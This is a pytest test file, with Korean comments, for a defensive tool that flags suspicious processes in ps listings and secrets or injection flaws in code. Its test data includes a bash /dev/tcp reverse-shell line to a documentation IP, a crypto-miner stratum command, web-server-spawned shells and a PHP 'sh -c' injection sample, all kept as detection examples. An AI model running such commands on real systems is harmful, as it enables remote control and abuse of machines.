"""실행 중인 프로그램 살펴보기, 그리고 비밀 값을 인자로 넘기는 코드 찾기."""

import re
import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab import code_args, process_tool
from lab.any_tool import tool_for_file, tool_for_text
from lab.code_check import check_code
from lab.key_tool import letters
from lab.process_tool import hidden, is_process, listing, look_process, read_rows, sample_process
from lab.regex_check import LOOKS, judge

MEMORY, TEMP, OLD, LIAR, KERNEL, SHELL, REMOTE, MINER, ROOT, DEBUG, TUNNEL, SECRET = "파일 없이 메모리에서 도는 프로그램", "임시 폴더에서 도는 프로그램", "지워지거나 바뀐 파일로 도는 프로그램", "이름을 속인 프로그램", "커널인 척하는 프로그램", "웹 서버가 띄운 셸", "바깥에서 조종하는 통로로 보임", "암호화폐를 캐는 프로그램", "관리자(root)로 도는 웹 앱", "디버거를 바깥에 엶", "바깥으로 길을 연 프로그램", "명령줄에 비밀 값이 보임"
DAY = "Sat Dec 26 13:26:40 2026"
# 진짜 procps-ng 4.0.4가 내보낸 모양(이름만 바꿈)
AUX = """\
USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.0  70140 11044 ?        SLl  13:26   0:00 /sbin/init splash
root         2  0.0  0.0      0     0 ?        S    13:26   0:00 [kthreadd]
root         4  0.0  0.0      0     0 ?        I<   13:26   0:00 [kworker/R-rcu_gp]
www-data   512  0.0  0.0   3164  1632 ?        S    13:26   0:00 sh -c id
kim        600  0.0  0.0   3104  2012 ?        S    Dec25   0:00 [kworker/0:1-events]
"""
TREE = """\
USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         2  0.0  0.0      0     0 ?        S    13:26   0:00 [kthreadd]
root         3  0.0  0.0      0     0 ?        S    13:26   0:00  \\_ [pool_workqueue_release]
root       382  0.2  0.1 1740748 26536 ?       Ss   13:26   0:00 nginx: master process /usr/sbin/nginx
www-data   387  0.0  0.0   3164  1632 ?        S    13:26   0:00  \\_ nginx: worker process
www-data   430  6.1  0.7 39643960 124056 ?     Sl   13:26   0:00      \\_ /bin/sh -i
root       527  0.0  0.0   4748  3692 ?        Ss   13:26   0:00      |   \\_ sleep 60
root       700  0.0  0.0   4748  3692 ?        Ss   13:26   0:00 sleep 5
"""


def look(*rows, files=()):
    base = [(1, 0, "root", DAY, "0.0", "/sbin/init"), (2, 0, "root", DAY, "0.0", "[kthreadd]"), (3, 2, "root", DAY, "0.0", "[ksoftirqd/0]")]
    return look_process(listing([*base, *((pid, ppid, user, DAY, "0.0", args) for pid, ppid, user, args in rows)], [(pid, "root", "Dec 26 13:27", path) for pid, path in files]))


def found(*rows, files=()):
    return {f.title: f.severity for f in look(*rows, files=files).findings}


@pytest.mark.parametrize("args, path, want", [
    ("/usr/sbin/nginx", "/usr/sbin/nginx", {}), ("/usr/sbin/nginx", "/usr/sbin/nginx (deleted)", {OLD: "낮음"}), ("update", "/memfd:x (deleted)", {MEMORY: "중간"}), ("runc init", "/memfd:runc_cloned:/proc/self/exe (deleted)", {}), ("/tmp/a/run", "/tmp/a/run", {TEMP: "중간"}),
    ("/tmp/a/run", "/tmp/a/run (deleted)", {TEMP: "높음"}), ("run", "/dev/shm/.kw", {TEMP: "높음"}), ("/usr/sbin/sshd", "/home/kim/x", {LIAR: "높음"}), ("/usr/bin/java -version", "/usr/lib/jvm/java-21/bin/java", {}), ("[kworker/0:1]", "/home/kim/x", {KERNEL: "높음", LIAR: "높음"}),
    ("/tmp/.mount_app/app", "/tmp/.mount_app/app", {}), ("python3 /tmp/x.py", "/usr/bin/python3.12", {TEMP: "중간"}), ("vi /tmp/x.py", "/usr/bin/vim", {}), ("python3 -c print(1) /tmp/x", "/usr/bin/python3.12", {}),
])
def test_files(args, path, want):
    assert found((50, 1, "kim", args), files=[(50, path)]) == want


@pytest.mark.parametrize("rows, want", [
    ([(50, 1, "kim", "[kworker/0:1]")], {KERNEL: "높음"}), ([(50, 2, "root", "[kworker/0:1-events]")], {}), ([(50, 1, "kim", "[sh] <defunct>")], {}),
    ([(50, 1, "root", "nginx: master process nginx"), (51, 50, "www-data", "/bin/sh -i")], {SHELL: "높음"}), ([(50, 1, "shop", "/usr/bin/python3 /srv/venv/bin/gunicorn app:app"), (51, 50, "shop", "sh -c convert a.png b.jpg")], {SHELL: "중간"}),
    ([(50, 1, "root", "sshd: kim"), (51, 50, "kim", "-bash")], {}), ([(50, 1, "www-data", "php-fpm: pool www"), (51, 50, "www-data", "/usr/bin/convert a b")], {}), ([(50, 1, "kim", "bash -i >& /dev/tcp/203.0.113.9/443 0>&1")], {REMOTE: "높음"}),
    ([(50, 1, "kim", "./k -o stratum+tcp://pool.example:3333")], {MINER: "높음"}), ([(50, 1, "root", "node /srv/shop/server.js")], {ROOT: "중간"}), ([(50, 1, "shop", "node /srv/shop/server.js")], {}), ([(50, 1, "root", "java -Xmx1g -jar /srv/shop.jar")], {ROOT: "중간"}),
    ([(50, 1, "root", "gunicorn: master [app:app]"), (51, 50, "shop", "gunicorn: worker [app:app]")], {}), ([(50, 1, "root", "bash -c node server.js")], {}), ([(50, 1, "root", "tail -f /var/log/gunicorn.log")], {}),
    ([(50, 1, "shop", "node --inspect=0.0.0.0:9229 app.js")], {DEBUG: "높음"}), ([(50, 1, "shop", "node --inspect=127.0.0.1:9229 app.js")], {}), ([(50, 1, "shop", "java -agentlib:jdwp=transport=dt_socket,server=y,address=*:5005 Main")], {DEBUG: "높음"}),
    ([(50, 1, "kim", "ngrok http 8000")], {TUNNEL: "중간"}), ([(50, 1, "kim", "python3 -m http.server 8000")], {TUNNEL: "중간"}), ([(50, 1, "kim", "ssh -N -R 9000:localhost:22 a.example")], {TUNNEL: "중간"}), ([(50, 1, "kim", "ssh -L 9000:localhost:22 a.example")], {}),
])
def test_names_and_lines(rows, want):
    assert found(*rows) == want


@pytest.mark.parametrize("before, after", [("app --password {0} -v", "app --password **** -v"), ("app --db-password={0}", "app --db-password=****"), ("mysqldump -u b -p{0} shop", "mysqldump -u b -p**** shop"), ("env API_KEY={0} app", "env API_KEY=**** app"), ("curl -u me:{0} https://a", "curl -u me:**** https://a"), ("app redis://:{0}@db:6379", "app redis://:****@db:6379"), ("curl -H Authorization: Bearer {0}", "curl -H Authorization: Bearer ****")])
def test_secrets_are_hidden(before, after):
    value = letters(14, 68)
    assert hidden(before.format(value)) == after and found((50, 1, "kim", before.format(value))) == {SECRET: "중간"} and value not in repr(look((50, 1, "kim", before.format(value))))


@pytest.mark.parametrize("args", ["mysql -u b -px xxxxxxx shop", "mysql -u b -pxxxxxxxx shop", "app --password-file /run/secrets/db", "app --token-url https://a.example", "app --password /etc/shop/pw", "app --password --verbose", "docker run -p 8080:80 shop", "app --secret=$SECRET"])
def test_not_a_secret(args):
    assert SECRET not in found((50, 1, "kim", args))


def test_real_shapes():
    assert {f.title for f in look_process(AUX).findings} == {SHELL, KERNEL}
    tree = read_rows(TREE)
    assert [tree[p].parent for p in ("3", "387", "430", "527", "700")] == ["2", "382", "387", "430", ""] and tree["430"].args == "/bin/sh -i" and [f.title for f in look_process(TREE).findings] == [SHELL]
    full = read_rows("UID        PID  PPID  C STIME TTY          TIME CMD\nroot       382     1  0 13:26 ?        00:00:00 sleep  60 a\n")
    assert (full["382"].parent, full["382"].user, full["382"].args) == ("1", "root", "sleep  60 a")
    korean = read_rows("    PID    PPID USER      STARTED %CPU COMMAND\n     50       1 kim 토 12월 26 13:26:40 2026  0.0 sleep 60\n")
    assert (korean["50"].started, korean["50"].args) == ("12월 26 13:26:40", "sleep 60")


def test_notes_say_what_is_missing():
    assert any("/exe" in n for n in look_process(AUX).notes) and any("PPID" in n for n in look_process(AUX).notes) and not any("PPID" in n for n in look((50, 1, "kim", "x"), files=[(50, "/usr/bin/x")]).notes)


def test_page(client):  # noqa: F811
    page = send(client, "/tools/process", sample="1").get_data(as_text=True)
    assert all(t in page for t in (SHELL, KERNEL, TEMP, ROOT, SECRET, OLD)) and "2026!" not in page and "찾지 못했습니다" in send(client, "/tools/process", text="안녕").get_data(as_text=True)
    assert tool_for_text(sample_process()) == "process_tool" == tool_for_file("programs.txt", AUX.encode())


@pytest.mark.parametrize("text", ["", "안녕", "PID COMMAND", "CONTAINER ID   IMAGE   COMMAND   CREATED\nab12 nginx run 1", "PID는 프로그램의 번호이고 COMMAND는 명령입니다.\n1 2 3"])
def test_other_text(text):
    assert not is_process(text)


def test_nothing_explodes():
    for module in (process_tool, code_args):
        for name, rule in vars(module).items():
            for each in rule if isinstance(rule, list) else rule.values() if isinstance(rule, dict) else [rule]:
                if isinstance(each, re.Pattern):
                    risk = judge(each.pattern, search=False)
                    assert risk.level != "높음" or LOOKS in risk.notes, name
    start, head = time.time(), "    PID    PPID USER                              STARTED %CPU COMMAND\n"
    row = f"     50       1 kim                {DAY}  0.0 "
    for text in (head + row + "a " * 9000, head + row + "mysql " * 3000, head + row + "curl -u " * 2000, head + row + "|" * 15000, "PID " * 90000, "A " * 90000 + "PID COMMAND", listing([(i, i - 1, "www-data", DAY, "0.0", "sh -i") for i in range(1, 9000)]), "\n".join(f"/proc/{i}/exe -> /tmp/a" for i in range(9000)), head + row + "ssh " * 4000, head + (row + "x\n") * 9000):
        if is_process(text):
            look_process(text)
    assert time.time() - start < 10


# ---- 코드 검사: 비밀 값을 인자로 넘기는 것 ----

CODES = [
    ("python", 'subprocess.run(["mysqldump", "-u", "b", f"-p{pw}", "shop"])', 1), ("python", 'subprocess.run(["x", "--password", pw])', 1), ("python", 'subprocess.run(["x", "--password=" + pw])', 1), ("python", 'subprocess.run(["x", "--password-file", pw])', 0), ("python", 'p.add_argument("--password", help="x")', 0),
    ("python", 'cmd = ["mysqldump", "-u", "b", "-p" + pw, "shop"]\nsubprocess.run(cmd)', 1), ("python", 'subprocess.run(["docker", "run", "-p", port])', 0), ("python", 'subprocess.run(["curl", "-u", f"me:{pw}", u])', 1), ("python", 'subprocess.run(["sshpass", "-p", pw, "ssh", h])', 1), ("python", 'subprocess.run(["x", "--password", "-"], input=pw)', 0),
    ("js", 'execFile("mysqldump", ["-u", "b", `--password=${pw}`, "shop"], done);', 1), ("js", 'spawn("x", ["--token", token]);', 1), ("js", 'program.option("--token <x>", "t");', 0), ("js", 'await run("7z", ["a", `-p${pw}`, out]);', 1), ("php", 'proc_open(["mysqldump", "--password=" . $pw], $a, $b);', 1),
    ("go", 'exec.Command("x", "--password="+pw)', 1), ("go", 'exec.Command("x", "--password", pw)', 1), ("go", 'exec.Command("x", fmt.Sprintf("--password=%s", pw))', 1), ("go", 'exec.Command("docker", "login", "--password-stdin")', 0), ("java", 'new ProcessBuilder("mysqldump", "--password=" + pw, "shop").start();', 1),
    ("kotlin", 'ProcessBuilder("mysqldump", "--password=$pw").start()', 1), ("cs", 'Process.Start("x", $"--password={pw}");', 1), ("cs", 'start.ArgumentList.Add($"--password={pw}");', 1), ("cs", 'start.Arguments = "-u b --password=" + pw;', 1), ("ruby", 'system("mysqldump", "-u", "b", "-p#{pw}")', 1), ("ruby", 'system("x", "--password", pw)', 1),
    ("rust", 'Command::new("x").arg("--password").arg(&pw).status()?;', 1), ("rust", 'Command::new("x").arg(format!("--password={}", pw)).status()?;', 1), ("rust", 'Command::new("x").env("P", &pw).status()?;', 0),
]


@pytest.mark.parametrize("lang, code, want", CODES)
def test_secret_in_arguments(lang, code, want):
    issues = [i for i in check_code(code + "\n", lang=lang).issues if i.key == "argpass"]
    assert len(issues) == want and all(i.severity == "낮음" and i.good for i in issues)


@pytest.mark.parametrize("lang", code_args.GOOD)
def test_good_example_is_quiet(lang):
    assert "argpass" not in {i.key for i in check_code(code_args.GOOD[lang] + "\n", lang=lang).issues}


@pytest.mark.parametrize("found_by, want", [('db.get("SELECT id FROM a WHERE id = ?", [req.params.id])', set()), ("Album.findByPk(req.params.id)", set()), ("cache.get(req.params.id)", {"traversal"}), ("req.query", {"traversal"})])
def test_js_row_from_table_is_not_a_given_path(found_by, want):
    assert {i.key for i in check_code(f'app.get("/a/:id", signedIn, async (req, res) => {{\n  const a = await {found_by};\n  res.download(path.join("/srv", `${{a.id}}.7z`));\n}});\n', lang="js").issues} & {"traversal"} == want


@pytest.mark.parametrize("row, want", [("if (!REPORT.matches(name)) return@get", set()), ("if (!REPORT.containsMatchIn(name)) return@get", {"traversal"}), ("if (!name.matches(REPORT)) return@get", set())])
def test_kotlin_named_pattern(row, want):
    assert {i.key for i in check_code(f'fun Route.a() {{\n    get("/a/{{name}}") {{\n        val name = call.parameters["name"]!!\n        {row}\n        call.respondFile(File("/srv", name))\n    }}\n}}\n', lang="kotlin").issues} == want


@pytest.mark.parametrize("first, want", [('["ls", $_GET["a"]]', set()), ('["sh", "-c", $_GET["a"]]', {"cmdi"}), ('[$_GET["a"], "x"]', {"cmdi"}), ('"ls " . $_GET["a"]', {"cmdi"})])
def test_php_array_skips_the_shell(first, want):
    assert {i.key for i in check_code(f"<?php\n$p = proc_open({first}, $a, $b);\n", lang="php").issues} == want
